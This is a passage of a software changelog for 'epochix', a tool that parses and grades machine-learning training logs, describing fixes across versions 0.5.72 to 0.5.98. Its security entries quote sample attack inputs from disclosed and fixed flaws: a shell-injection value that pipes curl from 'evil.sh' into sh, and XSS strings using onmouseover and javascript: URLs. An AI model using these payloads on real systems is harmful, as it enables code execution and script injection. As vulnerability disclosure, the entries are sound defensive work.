  cross-validation actually reports. The spread — the entire reason to
  cross-validate, and the one thing a mean cannot tell you — is reported by
  `epochix check`:

  ```
  cross-validation
    accuracy            5 folds    0.905 +/- 0.02589   (min 0.8688, max 0.9375)
    fold order carries no meaning, so no trend is charted.
  ```

  Three real formats are read: scikit-learn's `cross_val_score(verbose=3)`,
  `GridSearchCV(verbose=3)`, and the hand-written `Fold N: metric = value`
  loop. A log that prints its own mean keeps it and is not given a second one.

- **GridSearchCV hyperparameters were charted as metrics.** Its rows carry the
  candidate being tried next to the score (`max_depth=3;, score=0.933`), so
  `max_depth` was plotted as a result — the estimator-repr fault from 0.5.96 in
  a place the shape-based guard could not see. Only the score is taken from a
  fold row now. The `total time=` column stopped becoming a metric too.

- **A run with fewer than three metric events produced no story at all** — no
  frames, no grade, no summary, and a successful exit code. The engine buffers
  events until the task classifier has three to work with, and nothing emptied
  that buffer when the run ended. `echo "Test accuracy: 0.9820" > tiny.log`
  produced `{"final_grade": null, "story_summary": null}`. That is the ordinary
  shape of a classical-ML script, and it is what cross-validation reduces to
  once folds are aggregated.

- **A run whose only metric had an unrecognised name told no story.** The
  CUSTOM primary key stayed `val_loss`, matched no event, and produced nothing
  — which is precisely what scikit-learn's own `cross_val_score` verbose output
  is, since it never names the metric it scored.

- **Plain `accuracy` is graded on the accuracy scale again.** Only
  `val_accuracy` counted as on-scale, so a run reporting the train-side or
  cross-validated form was graded on improvement — and with a single reading
  that left 90.5% ungraded entirely.

- **A CUSTOM run reported a primary metric it never logged.** The auto-detected
  name was only written back when a task was detected, and CUSTOM leaves that
  unset, so the placeholder chosen at run creation survived into the summary
  and exports.

- The compound-metric-name rule spanned a number into the following word,
  pairing `10` with `train_loss` in `Epoch 1/10 train_loss=0.5` to make the
  nonsense key `10_train_loss`. Harmless only because unrecognised joins are
  discarded.

---

## [0.5.97] — 2026-08-17

### Fixed

- **A regression grade no longer depends on the target's units.** A real
  scikit-learn Ridge model — **R² 0.9960**, an excellent fit — was graded **F**,
  purely because its targets ran into the hundreds.

  The regression bands are MAE bands (A+ at 0.01, F above 2.5), and MAE carries
  whatever units the target has. An MAE of 9.8 is excellent for house prices
  and terrible for a probability, so those numbers only mean anything when the
  target is normalised. This was worse than the dataset-blindness the project
  already discloses: blind would be declining to judge; this judged confidently
  and wrongly.

  Grade bands now belong to a **metric** as well as a task. **R²** is the one
  regression metric with a scale of its own — the fraction of variance
  explained, 1.0 perfect, below 0 worse than predicting the mean — so it gets
  real bands and is preferred as the regression primary metric. MAE, RMSE and
  MSE are graded on **improvement** instead, the only honest reading of an
  error whose units are unknown. Gaze keeps its absolute MAE bands, because
  gaze MAE is an angle: 0.5° is excellent and 20° poor whatever the dataset.

  `epochix check` now says so when a regression log has no R².

- **A single measurement is no longer given a verdict.** With one reading of a
  unit-bearing metric there is no scale to place it on and no movement to score
  it by, so the run is marked **I** (incomplete) — the grade the enum has always
  carried and both surfaces already colour — instead of being scored against
  bands built for someone else's data.

- **The story no longer contradicts the grade.** A run's phase is inferred from
  how far its metric has moved, and one reading cannot move, so every run began
  in *awakening*: a single fit scoring R² 0.996 was narrated *"Random
  predictions define epoch ?"* directly beneath its A+. For a bounded
  higher-is-better metric the first reading is now placed by where it sits on
  its own scale. That same sklearn run now reads *"Excellence achieved."*

- **`run --json` emitted invalid UTF-8 on Windows.** The document was written
  with `ensure_ascii=False` and then encoded with the process locale — cp1252,
  where the em dash the narratives are full of becomes the single byte `0x97`.
  JSON is defined as UTF-8, so piping the output into `json.load` failed with
  *"invalid start byte"*. It was intermittent: the narrative template is chosen
  from a hash of the run id, so the same log produced valid output one run and
  undecodable output the next. The documented GitHub Action pipes this output
  directly and would have hit it on a Windows runner.

- The VS Code extension's **standalone** grader — a separate implementation used
  when Python is absent — carried the same MAE bands, so the same log could be
  graded one way with the sidecar and another without. It now mirrors the
  metric-aware rules, with tests on both sides.

---

## [0.5.96] — 2026-08-17

### Added

- **Classical ML is supported properly** — XGBoost, LightGBM, CatBoost and
  scikit-learn, not just deep learning.

  A new `boosting` parser reads round-by-round evaluation rows and keeps the
  **training and validation curves apart**. They used to collapse: the key
  pattern stopped at the `-` in `validation_0-logloss`, so both eval sets were
  read as `logloss` and the second was dropped as a duplicate. One curve was
  charted and called the whole story — while the distance between the two IS
  the overfitting signal. A real XGBoost run now reports it:

  > Epoch 39: 0.0804, below the best of 0.0781 at epoch 32. The model has
  > passed its peak — the earlier checkpoint is the better one.

  LightGBM's `valid_0's l2` (apostrophe and space inside the metric name) and
  CatBoost's `learn:`/`test:` columns are read too, and the boosting round
  becomes the x-axis.

- **The VS Code extension opens on classical ML.** The detector only knew
  neural-network shapes, so an XGBoost run scored 0.15 against a 0.45
  threshold and the dashboard never appeared. Regression had no signal at all.

- **The metric vocabulary covers classical ML**: `logloss`, `mlogloss`,
  LightGBM's `l1`/`l2`, `merror`, `matthews_corrcoef`, `balanced_accuracy`,
  `explained_variance` and others. Each of these previously fell through to
  the shared `custom` bucket, where unrelated metrics are drawn as one series.

### Fixed

- **A hand-written training loop produced no metrics at all.**
  `epoch 1 loss 0.680 acc 0.535` — no `=`, no `:` — parsed to nothing, because
  every pattern required a delimiter. The extension's detector scored that
  same line 0.90 and opened the dashboard, so the most common beginner print
  format got a dashboard that opened itself and then sat empty.

  Whitespace-separated pairs are now read, but only on a line that opens with
  a counter and only for names the normalizer recognises: a bare "word number"
  is also every sentence containing a number, and inventing a metric is worse
  than missing one.

- **Hyperparameters were charted as results.** `RandomForestClassifier(
  n_estimators=100, max_depth=8)` put `100` and `8` on the same `custom`
  series as a real F1 score. The torch version of this was fixed in 0.5.x by
  listing every torch kwarg by name; scikit-learn, XGBoost and LightGBM each
  have their own vocabulary, so the *shape* is matched instead — a CamelCase
  constructor call and its parentheses are configuration, never measurement.

- **Train and test scores were drawn as a trend.** `Train accuracy: 1.0000`
  and `Test accuracy: 0.9820` were both captured as `accuracy` and charted as
  a two-point series running 1.0 → 0.982 — a decline the model never had.
  They measure different data and are now separate series. Likewise
  `val_rmse`/`val_mae`/`val_r2`, which were stripped to their training form
  and collapsed into one zig-zagging line.

- **"F1 score: 0.98" was recorded as a metric called `score`**, and joined the
  custom bucket alongside anything else unnamed.

- **Ordinary regression was relabelled a gaze model.** Any run whose MAE was
  below 10 got promoted to eye-tracking: a plain Ridge model reporting MAE
  9.83 was narrated as *"the model sees the face but not the gaze"* with the
  value printed in **degrees**. The task, the story and the unit were all
  inferred from one number's magnitude. Gaze now requires a gaze-shaped metric
  name.

- **The regression story named the wrong metric.** The templates wrote "MAE"
  into every sentence regardless, so a run graded on RMSE read *"MAE
  68.0337"* — the number read correctly and then labelled as a metric the run
  never logged. All 40 regression and gaze templates (en/fa/fr) now name the
  series the value came from.

- **MAPE graded backwards on the validation split.** `val_mape` contains
  `map`, a higher-is-better hint, so a run whose percentage error was falling
  graded F while a worsening one graded A+. Plain `mape` had been pinned for
  exactly this reason; every split form is now pinned too.

---

## [0.5.95] — 2026-08-14

### Fixed

- **The prefilled bug report was still double-encoded.** 0.5.76 claimed to fix
  this. It did not: a tester's report still arrived reading
  `%23%23%23 What looks wrong%3F` instead of `### What looks wrong?`.

  The earlier fix decoded the query and rebuilt the `Uri` with `Uri.from`. That
  is a **no-op** — `Uri` stores its query already decoded, so `Uri.parse(url)`
  and the rebuilt `Uri` are byte-identical. It could not have helped, and no
  test compared the two.

  The real cause is one branch in VS Code's own opener:

  ```js
  n = (typeof target === "string" && unchanged) ? target
                                                : encodeURI(uri.toString(true));
  ```

  Given a `Uri`, `toString(true)` writes the query back as raw text and
  `encodeURI` escapes `%`, so every existing escape gains a second round:
  `%23` leaves as `%2523`. Given the original **string**, it is sent untouched.
  Plain `Uri.toString()` is worse again — it escapes the `&` and `=`
  separators, so the receiving site sees one nameless parameter and no `body`
  at all.

  Every external link now goes through a single `openExternalUrl(url)` that
  keeps the string. A test asserts nothing else in the extension calls
  `env.openExternal`, because each previous attempt failed by reintroducing it
  somewhere new.

- **Export could fetch the wrong metric.** The same defect on the export URL:
  a metric name containing `#` or `?` arrived double-encoded, and one
  containing `&` was truncated at it — so the export quietly returned a series
  nobody asked for rather than failing. Spaces, `%` and non-ASCII names were
  unaffected, which is why it went unnoticed.

---

## [0.5.94] — 2026-08-11

### Changed

- **One installer. `pip install epochix` now does everything** — no extras for
  any export format.

  GIF already moved to core in 0.5.92 (pillow). PDF was the hard one: WeasyPrint
  needs GTK system libraries, and `pip install weasyprint` *succeeds* on Windows
  before the import dies loading `libgobject-2.0-0`. Making it a default would
  have broken `pip install epochix` for an entire platform, so it was never an
  option.

  The PDF is rendered with **fpdf2** instead — pure Python, 3.2 MB, its
  dependencies are wheels with no system libraries. The report keeps the same
  shape (cover with the grade, a page per training phase, final metrics) and
  the text stays **real selectable text**, not a rasterised page.

  Verified on a clean wheel install with no extras: JSON 20 KB, Markdown 1 KB,
  GIF 32 KB, PDF 4 KB — all four from one install.

  `epochix[pdf]` and `epochix[gif]` remain as empty aliases so existing
  commands, docs and anyone's notes keep working.

### Fixed

- **Em dashes became `?` in the PDF.** fpdf2's core fonts are Latin-1 and the
  narratives are full of typographic punctuation, so a bare encode produced
  *"63.5% accuracy ? only one direction from here"*. `console_safe` looked like
  the fix but short-circuits when the console can encode — correct for a
  terminal, wrong for a PDF. Split out `transliterate()`, which applies the
  same table unconditionally, and both surfaces now share it.

- **`epochix doctor` reported "PDF export unavailable" while PDF worked.** It
  kept probing `weasyprint` after the backend moved to fpdf2 — advice for a
  package no longer used, about a feature that works. The exact class of false
  statement this tool exists to catch, made by the tool itself. Caught by
  running `doctor` on the published wheel rather than reading the code.

---

## [0.5.92] — 2026-08-11

### Changed

- **GIF export needs no extra install.** Pillow is a core dependency now, so
  `pip install epochix` gets you the animated GIF — the shareable artefact was
  behind a second install for no good reason. Verified on a clean wheel
  install: 32 KB valid GIF, nothing extra fetched. The `gif` extra still exists
  as an empty alias so `pip install 'epochix[gif]'` keeps working.

### Fixed

- **PDF failed with a 500 even for users who installed the extra.** On Windows
  `pip install weasyprint` **succeeds** and the import then dies loading
  `libgobject-2.0-0`, because WeasyPrint needs GTK system libraries the wheel
  does not carry. That is an `OSError`, which nothing caught — so the person
  who followed our own instruction got an unhandled server error telling them
  to install what they had just installed.

  Both causes now raise `PdfUnavailable` and answer 501 with a message that is
  actually true: the extra, the GTK requirement, **and** the route that needs
  no install at all — export HTML and print it to PDF from the browser, since
  the HTML is a single self-contained file.

  This is also why weasyprint cannot become a core dependency the way pillow
  did: it would make `pip install epochix` fail on Windows.

- **`epochix doctor` crashed on a machine with a broken optional extra.** It
  probes each extra with `__import__` and caught only `ImportError` — so
  weasyprint's GTK `OSError` took the whole command down with a traceback. That
  is precisely the machine someone runs `doctor` on. It now reports the broken
  import as a **finding** (`BROKEN - installed but fails to import: …`), which
  is the diagnosis rather than an obstacle to it.

  Surfaced because making pillow core un-skipped every GIF test in CI for the
  first time, which in turn ran `doctor` in an environment that had the broken
  extra installed.

---

## [0.5.91] — 2026-08-11

### Fixed

- **PDF export answered 500 instead of telling you to install the extra.**
  `build_pdf` raises `ImportError` when WeasyPrint is absent, but the route
  caught only `NotImplementedError`, so it escaped as an unhandled server
  error. The GIF route beside it has always answered 501 with
  *"pip install 'epochix[gif]'"*.

  A 500 reads as "this product is broken"; a 501 naming the package reads as
  "you need one more install". For someone trying the tool for the first time
  that is the difference between a bug report and a `pip install`.

  Found by cold-installing the published wheel from PyPI into a clean
  environment — no extras, exactly what a new user gets — and hitting every
  export route the way they would.

### Verified (pre-tester readiness)

- The published **0.5.90** wheel, installed fresh from PyPI: `epochix demo`
  grades the bundled run, a piped training log grades A, `epochix check`
  explains what it can and cannot read, `epochix list` shows both runs,
  `epochix doctor` prints diagnostics plus the report link, the dashboard
  serves on 200, and HTML / Markdown / JSON export at 165 KB / 650 B / 18 KB.

---

## [0.5.90] — 2026-08-10

### Fixed

- **`import-wandb` and `import-tensorboard` crashed with a traceback when the
  port was busy.** Both start their own server through `LiveReporter`, so the
  bind failure happened inside a background asyncio task and surfaced as a raw
  uvicorn stack plus `SystemExit(3)`. `run` has printed *"Port 7860 is already
  in use — try `--port 7861`"* since 0.5.32; these commands were added without
  the guard.

  Not a corner case: the likeliest reason 7860 is taken is that an epochix
  dashboard is already open, which describes exactly the person importing runs.
  Found by running the real command against the live W&B API rather than
  calling the function.

### Verified

- **The W&B importer, against the live API** (task #28 — previously blocked on
  an account). All three documented forms import and grade correctly: a remote
  `entity/project/run_id`, a local `wandb/` directory, and a single
  `run-*.wandb` file.

  The 0.5.85 sampling fix is now confirmed on real data rather than a stub: an
  800-step run returns **800 records from `scan_history()` and 500 from the old
  sampled `history()`**. Pre-fix, that run imported as 500 points presented as
  the whole run — moving the final value, the peak and the grade. A nonexistent
  run raises a named `CommError`, not a traceback.

---

## [0.5.89] — 2026-08-06

### Security

- **`safeUrl` did not stop `javascript:`.** It tested the string it was handed,
  but browsers strip TAB, LF and CR from a URL *before* parsing the scheme — so
  `java<TAB>script:alert(1)` sailed past the check and then executed. Four
  variants were confirmed live in a real DOM. It now tests what the browser
  will see, and refuses protocol-relative `//evil.com` as well.

  Nothing was exploitable: no caller had reached for it yet. That made it worse
  rather than better — an unused guard that does not guard is a trap for
  whoever uses it first. Eighteen cases now cover it.

### Fixed

- **`run --json --export md` emitted invalid JSON.** The export confirmation
  printed to stdout *after* the document, so `json.load` died on "Extra data:
  line 2". The 0.5.80 guard covered the line printed before it and missed the
  one after. Informational output now goes to stderr when stdout is carrying
  JSON — redirected, not silenced, so it is still seen.

- **A missing optional dependency was reported as a bad directory.** With no
  `tensorboard` installed, `import-tensorboard` swallowed the ImportError into
  a per-directory warning and told the user *"No scalar events found. Point
  this at the directory holding events.out.tfevents.*"* — advice that is simply
  wrong for that cause. It now says which package to install. A genuinely
  corrupt sub-directory is still skipped, so one bad run cannot abandon the
  others.

- **`import-wandb` on a local path crashed with a raw traceback** when `wandb`
  was not installed, and again on a truncated `.wandb` file ("Invalid header").
  Neither is exotic — a *running* job has a `.wandb` being written. Both are
  clean messages now, and an unreadable file is skipped rather than abandoning
  the whole directory.

### Changed

- The control-character scan now covers `frontend/` and `epochix-vscode/`, not
  only `src/epochix`. It was added after a shell heredoc turned a character
  range into LITERAL control bytes inside a regex in `escape.js` — which still
  worked, which is exactly why nothing would have caught it. Test files are
  exempt: a test for ANSI stripping has to contain real ESC bytes.

---

## [0.5.88] — 2026-08-05

### Added

- **"this looks wrong" on every reading (#56 complete).** The dashboard could
  report that *something* was off; it could not report that *this number* was
  wrong. That distinction matters here more than in most products: the
  characteristic failure is a page that renders perfectly and states something
  false — a grade on the wrong metric, a peak on the wrong epoch, a narrative
  about progress that did not happen. A report saying "the dashboard looks odd"
  cannot be acted on; one carrying the epoch, the value and the sentence
  written about it can.

  The control sits beside the narrative it disputes, quiet until hovered, and
  opens a prefilled issue with epoch, metric, value, grade, phase, task and
  version — and **no run name, file path or log content**, verified by test and
  in a live browser. A bug report should not be how a project name reaches a
  public issue tracker.

### Changed

- Issue dispatch moved to one `report.js` shared by the global button and the
  per-frame control. The dashboard runs in three environments and a webview
  discards `window.open` **silently** — the button looks like it worked. That
  exact failure already shipped once, for export; one implementation means it
  cannot ship twice.

---

## [0.5.87] — 2026-08-05

### Fixed

- **"Watch Active Terminal" could promise to watch and then do nothing.** The
  whole terminal→dashboard journey rides on VS Code shell integration: without
  it, `onDidStartTerminalShellExecution` never fires and no output is ever
  captured. The command announced *"Watching terminal X. Start your training
  command now."* regardless, then sat silent forever.

  It now checks `terminal.shellIntegration` and says so, with a link to the VS
  Code docs and the pipe fallback (`python train.py | epochix`). Worded as "not
  active yet" rather than "unsupported", because shell integration comes up a
  moment after a terminal opens and a flat claim would be a false alarm on a
  freshly opened one.

  This command already carried a comment about the same failure from a
  different cause. Same shape, second source.

### Verified (no change needed)

- Training detection was driven against all 30 real log fixtures plus the three
  bundled demos: it fires on every one and stays silent on garbage. Fed as a
  live trickle it fires within **1 line** for Keras, Lightning, HuggingFace,
  fastai and key=value logs, and 5 for Ultralytics YOLO, which prints a banner
  first. Six kinds of ordinary terminal output — pip, pytest, npm, git, docker,
  ls — produced no false positives, so the dashboard will not ambush someone
  who is not training.

---

## [0.5.86] — 2026-08-05

### Fixed

- **The comparison never told you why one run won.** `/api/compare` has
  returned a `narrative` since 0.5.43 — the plain-English explanation that the
  whole comparison feature exists to produce — and the compare view fetched it
  and dropped it on the floor. For these two runs the API was returning:

  > lower-lr finished ahead of baseline: 0.9020 against 0.7610 (val_accuracy).
  > baseline peaked at 0.8450 on epoch 7 and ended worse, at 0.7610. Had it
  > stopped at its best the gap would have been 0.0570 rather than 0.1410.

  and the screen showed a chart and two coloured legend entries. Task #46 was
  marked done; only the API half was. It now renders above the chart, escaped
  (it is built from run names, which come from log files), and stays absent
  when the engine declines to pick a winner — different metrics, or a gap
  inside the runs' own noise.

  Found by opening the compare view in a browser and reading the page. Nothing
  was broken, nothing errored, everything rendered — which is why no test and
  no scanner had anything to say about it.

---

## [0.5.85] — 2026-08-05

### Fixed

- **Importing a W&B run over the API silently downsampled it.** The importer
  called `run.history()`, which takes `samples=500` — its own docstring says
  *"if you are ok with the history records being sampled."* Any run longer than
  500 logged steps was imported as 500 points **presented as the run**, which
  moves the final value, the peak, and therefore the best-epoch call and the
  grade. Reporting a best epoch that is not the best epoch is exactly the kind
  of false statement this project refuses to make, and the sampling was
  invisible: the curve still looked like a curve.

  Now uses `scan_history()`, which pages through every record. It also yields
  plain dicts, so pandas is no longer implicitly required.

  The API path had never been exercised at all. It now is, against a stub
  `wandb` — everything but the network — including a 2000-step run that must
  import 2000 points and must not call `history()`.

---

## [0.5.84] — 2026-08-05

### Added

- **`epochix import-wandb <path>` — read W&B runs off local disk, no account.**
  The importer was API-only, which put the strongest thing we can say to a W&B
  user — *point it at the runs you already have* — behind a login and an API
  key. Every W&B run writes a directory; this reads it. Pass your `wandb/`
  folder, one run directory inside it, or the `run-*.wandb` file. Anything that
  is not an existing path is still treated as `entity/project/run_id` and
  fetched through the API.

  The layout is not what it looks like from outside, so this was built against
  a real run produced by `wandb.init()` under `WANDB_MODE=offline` rather than
  from assumption: there is no `wandb-summary.json` and no `output.log`, the
  history lives only in the binary `run-*.wandb` record log, and history items
  carry their name in `nested_key` rather than `key`. That file is the test
  fixture — a hand-written one would have encoded the wrong guesses and passed.

### Fixed

- **`mypy --strict` failed on any machine with `wandb` installed.** Same shape
  as the tensorboard case in 0.5.83: calls into wandb's untyped internals and a
  generated protobuf module whose attributes mypy cannot see. Invisible in CI,
  whose typecheck environment has no wandb, while failing for every developer
  who had it. Scoped to `epochix.integrations.wandb_import` and checked both
  with and without the package present.

---

## [0.5.83] — 2026-08-04

### Fixed

- **`epochix import-wandb` and `epochix import-tensorboard` were documented but
  did not exist.** Both importer modules carry a usage example naming a CLI
  command, and neither was registered — the only way to reach either was the
  Python API. Same shape as the `epochix batch` call in the shipped Action.

  Both are real commands now. `import-tensorboard <logdir>` needs no account
  and no network: verified against a real `events.out.tfevents.*` file, which
  imported as a graded run. `import-wandb <entity/project/run_id>` talks to the
  W&B API and therefore needs a key — it does **not** read a local `wandb/`
  directory, and it remains unverified against the live API.

- **`mypy --strict` failed wherever `tensorboard` was actually installed.** The
  import carried `# type: ignore[import-not-found]`, but an installed
  tensorboard ships no `py.typed`, so the real error is `import-untyped` and
  the inline ignore became "unused". CI never saw it because CI's typecheck
  environment has no tensorboard. Moved to the `[[tool.mypy.overrides]]` block
  beside PIL, which is correct in both environments; checked with and without.

### Changed

- The CLI contract test now also asserts that every `epochix <cmd>` shown as a
  shell example in `src/` docstrings resolves to a real command, not just those
  in `.github/actions`.

---

## [0.5.82] — 2026-08-03

### Fixed

- **`/api/version` reported the installed package, not the running code.**
  `__version__` came from `importlib.metadata.version("epochix")`, which reads
  the *installed* distribution's metadata. On a machine with a release
  installed alongside a source checkout, running from the checkout reported the
  installed number — it said 0.5.75 while serving 0.5.80 source.

  Not cosmetic: the VS Code extension compares `/api/version` against its own
  version to warn about a stale Python package, so a wrong answer either raises
  a false alarm or hides a real one. A `pyproject.toml` above the package root
  now means the tree's version is the truthful answer; installed copies keep
  using metadata, verified against a real built wheel.

---

## [0.5.81] — 2026-08-03

### Fixed

- **Every run the VS Code extension saved looked ungraded and still running.**
  Runs persisted through `POST /runs/{id}/event` kept the placeholder values
  set at creation, so `epochix list` showed them as:

  ```
  Y  01KZ...  [-]  custom  my run
  ```

  no grade, task `custom`, running spinner forever — however good the run was.
  The frames underneath were always correct and carried real per-epoch grades;
  only the row a user browses was wrong, which is why nothing noticed.

  The server now writes the summary back to the run row as each frame is
  produced, so the grade is right while the run is still live rather than only
  once something declares it over. `EventPushRequest` also gained a `finished`
  flag: the server cannot tell "the log ended" from "the next event is slow",
  and the extension now sets it on a final event after its batches drain.

  Found by driving the extension's real persist path against a live server.
  No test covered it because checking required listing runs after pushing some.

### Added

- `RunStore.update_run_summary()` — refreshes grade, task, primary metric and
  summary **without** stamping `finished_at`, which `finish_run` does and which
  is wrong while events are still arriving.

---

## [0.5.80] — 2026-08-03

### Fixed

- **The GitHub Action we ship had never worked.** `action.yml` ran
  `epochix batch <log> --json --headless` and parsed `d['id']` from stdout.
  There is no `batch` command, `run` had no `--json`, and no command printed
  JSON at all — every part of that step was fiction, so the Action failed for
  every caller since it shipped. Nothing caught it because the Action is YAML
  that CI never executes.

  `tests/unit/test_action_cli_contract.py` now compares every `epochix <cmd>`
  in `.github/actions` against the real command list, the same shape as the
  extension/OpenAPI test that caught the `/api/parse` endpoint.

- **The release SBOM listed zero dependencies.** `anchore/sbom-action` was
  pointed at `dist/`, a directory of unbuilt archives; syft reads
  `*.dist-info/METADATA` from *installed* packages, so it found nothing and
  emitted a valid, empty CycloneDX document. A scanner consuming it reports
  all-clear. Now installs the wheel into a scratch env and scans that, and the
  job fails if the result has under 10 components.

### Added

- **`epochix run --json`** — one JSON document on stdout (`id`, `name`,
  `final_grade`, `task`, `primary_metric`, `story_summary`) and nothing else,
  so automation can pipe it straight into `json.load`. Implies `--headless`.

- **A "Report a Bug" button in the VS Code sidebar**, opening a prefilled issue
  with the environment already filled in — including the Python package version
  answering on the sidecar, since a stale one silently degrades the whole
  product and has been the cause more than once. No run name, file path or log
  content is included.

### Changed

- The composite action moved from `setup-python` v5 to v7, matching our own
  workflows — the shipped action is the wrong place to lag, since old action
  runtimes get deprecated in *other people's* repos.

- `upload-artifact` and `download-artifact` are ignored for semver-major in
  Dependabot. They are a pair, `release.yml` uploads in one job and downloads
  in another, and the working combination shipped 0.5.79.

---

## [0.5.79] — 2026-08-02

### Security

- **The shipped GitHub Action could run attacker-supplied shell
  (`actions/code-injection`, 7 alerts).** `.github/actions/epochix/action.yml`
  interpolated `${{ inputs.log-file }}`, `${{ inputs.task }}` and step outputs
  directly into `run:` and `script:` bodies. GitHub substitutes an expression
  into the script *before* bash or Node parses it, so a log-file value of
  `x"; curl evil.sh | sh; "` executed in the caller's runner — and callers
  routinely wire these inputs to PR titles and branch names. Every value now
  reaches the script through `env:`, where it is data rather than source.

- **Workflow tokens were write-capable by default
  (`actions/missing-workflow-permissions`, 19 alerts).** All six workflows now
  declare `permissions: contents: read` at the top level. The four release jobs
  that genuinely need to write already declared it themselves, and none of them
  check out the repo.

- **Every action was referenced by a movable tag (`actions/unpinned-tag`,
  13 alerts).** A tag can be repointed at different code by whoever owns it.
  All 67 `uses:` are pinned to a 40-character commit SHA with the version kept
  as a trailing comment. Dependabot already watches this ecosystem and updates
  SHA pins in place.

- **A run name containing a regex backreference crashed the HTML export.**
  `re.sub` expands backslash escapes in a *string* replacement, so a run named
  `run\1` or `run\g<0>` raised `re.error` and returned a 500. Run names come
  from log files. The replacement is a function now, which is inserted
  literally. The exporter's hand-rolled escaper was also replaced with
  `html.escape` — it was correct, but there is no reason to keep re-deriving
  this after the frontend's eleven copies got it wrong.

- **Untrusted values reached log lines unescaped (`py/log-injection`,
  3 alerts).** A run id containing a newline forged log entries, and one
  containing ANSI escapes could colour the forgery to match. `log_safe` in
  `server/logsafe.py` now collapses control characters to `?` — marking the
  tampering rather than hiding it — at all three sinks in `ws.py` and `sse.py`.

- **The webview bridge accepted messages from any frame
  (`js/missing-origin-check`).** `vscode-bridge.js` now rejects any sender that
  is neither the embedding page nor the extension host. Deliberately a source
  check rather than an origin check: a webview's origin is an opaque
  `vscode-webview://<uuid>` that changes per session, so an origin allow-list
  would be either wrong or `*`.

---

## [0.5.78] — 2026-08-02

### Security

- **Stored XSS via run name (CodeQL `js/incomplete-html-attribute-sanitization`,
  11 alerts).** The dashboard had eleven copy-pasted `_esc` helpers, and every
  one escaped `&`, `<` and `>` but not quotes. Most were used inside attribute
  values, so a run named `x" onmouseover="alert(1)` closed the attribute and
  installed a live event handler. Run names come from log files — a training
  script was enough to trigger it, with no access to the machine, and it fired
  inside the VS Code webview too.

  Confirmed in a real DOM before the fix and re-checked after: the injected
  handler was a live attribute; it no longer is. All eleven copies are gone,
  replaced by one `escapeHtml` in `frontend/src/escape.js` that escapes both
  quote characters, so it is safe in text and attribute position alike. A
  `safeUrl` helper joins it for `href`/`src`, where escaping alone cannot stop
  `javascript:`.

---

## [0.5.77] — 2026-08-02

### Security

- **A configured LLM endpoint could be any URL scheme, including `file://`.**
  `EPOCHIX_LLM_URL` is user-set and `urllib.request.urlopen` honours `file:`,
  so a typo or a hostile config file turned "call my local model" into "read
  this path off the disk and feed it into a prompt". The endpoint is now
  checked against an `http`/`https` allow-list before the request is built.

- **A bidirectional control character sat in the source.** `gif_export.py`
  carried a live U+202E inside the docstring explaining why bidi characters
  are dangerous. These reorder how text *displays* without changing what the
  interpreter runs, so a reviewer and the machine can read a diff differently.
  It is gone, and a test now fails if any invisible format character reappears
  anywhere under `src/epochix`.

### Fixed

- **`pytest` tested the installed package, not your working tree.** With a
  released epochix in site-packages, a plain `python -m pytest` imported that
  copy instead of `src/`, so the suite passed against code you were not
  editing — locally the tree was 0.5.76 while the tests ran 0.5.75. Pytest now
  puts `src` first. CI was never affected; it builds from the tree.

### Changed

- The `metric_events` migration no longer builds its copy statement by string
  interpolation. Column names cannot be bound as query parameters, so that
  shape is one schema change away from real SQL injection; the statement is
  now a literal. Its first tests come with it — the migration rewrites
  databases that already exist on users' machines and nothing covered it.

- `bandit` runs in CI on every change, failing on medium and high findings.

---

## [0.5.76] — 2026-07-30

### Fixed

- **The prefilled bug report arrived double-encoded from VS Code.** The issue
  body showed `%23%23%23 What looks wrong%3F` instead of `### What looks
  wrong?`, and the `labels=correctness` was mangled badly enough that GitHub
  ignored it and opened a blank issue instead of the template.

  `vscode.Uri.parse()` treats an already percent-encoded query as literal text
  and encodes it a second time, so `%23` became `%2523`. Decoding the query
  once and handing the raw string to `Uri.from` leaves exactly one round of
  encoding.

  Missed because `window.open` in a browser does not re-encode, and that is
  the only path I tested — the same one-environment mistake as 0.5.56.

---

## [0.5.75] — 2026-07-30

### Added

- **Report a problem, from the dashboard.** Until now a tester had to know the
  repo URL and navigate to GitHub themselves — `epochix doctor` and the issue
  templates existed, but nothing connected a person looking at a wrong number
  to the place they could say so.

  The button beside Export opens a prefilled issue labelled `correctness`,
  carrying the **shape** of the run and nothing that identifies it: version,
  surface, metric, task, epoch count, last value, grade, browser. No run name,
  no file path, no log content — verified by assertion, not by inspection.

  In the VS Code webview it routes out through the extension host, the same
  path the exports use.

---

## [0.5.74] — 2026-07-30

### Added

- **`epochix doctor`** — diagnostics to paste into a bug report: versions, which
  optional extras resolve, whether the dashboard bundle shipped, and how many
  runs the database holds.

  It reports **only** that. Run names come from log files and file paths
  identify people's machines; neither belongs in a public issue, and a test
  asserts none of them appear in the output.

- **Two issue templates**, split on purpose:

  - *"A number or a sentence looks wrong"* — for when the product runs fine and
    says something untrue. This is the failure mode Epochix actually has: a
    wrong grade or a confident sentence about a NaN breaks no test and raises
    no error, so we only learn about it when someone says so.
  - *"Something is broken or does nothing"* — and it says explicitly that
    "it did nothing" is a real report, because several buttons have shipped
    that rendered correctly and were completely inert.

---

## [0.5.73] — 2026-07-30

### Fixed

- **NaN, infinity and negative losses were narrated as fact — with a verdict
  attached.** 0.5.72 stopped bounded metrics claiming impossible percentages,
  but only bounded metrics were guarded. Feeding deliberately malformed input
  produced:

  - `nan` → *"Last improvements are incremental. **nan**. Excellence within
    reach."*
  - `inf` → *"the metric sits at **inf**"*
  - `-3.2` loss → *"Last improvements are incremental. **-3.2000**. Excellence
    within reach."*

  Worse than the 110% case, because each attaches a confident judgement to a
  number that means nothing.

  The domain check now covers all three: non-finite values for any metric, and
  negatives for quantities with a hard floor at zero (losses, errors, MAE,
  RMSE, MAPE, perplexity, distances). Each says which fault it is — a NaN
  usually means the loss diverged, and saying so is more useful than silence.

  Healthy runs are untouched, and large legitimate values still pass: a
  `val_loss` of 38.4 and an `MAE` of 7.2 are ordinary readings, not errors.

---

## [0.5.72] — 2026-07-30

### Fixed

- **The story narrated impossible values as fact.** A `val_accuracy` of 1.1 was
  graded **A+** and described as *"At 110.0%, the model approaches its
  ceiling"* — an interpretation of a number that cannot exist. This is the
  123.6% fault in a new place: #38 fixed frames carrying the *wrong metric*,
  this was the right metric carrying an *impossible value*, with nothing
  checking the domain before building a confident sentence on it.

  A bounded metric outside [0, 1] now says what is actually known: the value,
  that it is out of range, and that the units are worth checking. No reading is
  given for that epoch.

  Deliberately **not** rejected at ingest — logging accuracy on a 0–100 scale
  is a common, legitimate pattern, and refusing it would break real users. The
  lie was in the narration, so that is what was fixed.

- **"X finished ahead of X"** in the comparison narrative. Two runs of the same
  experiment usually share a name; colliding labels now take a short id suffix,
  and only where the collision actually occurs.

### Changed

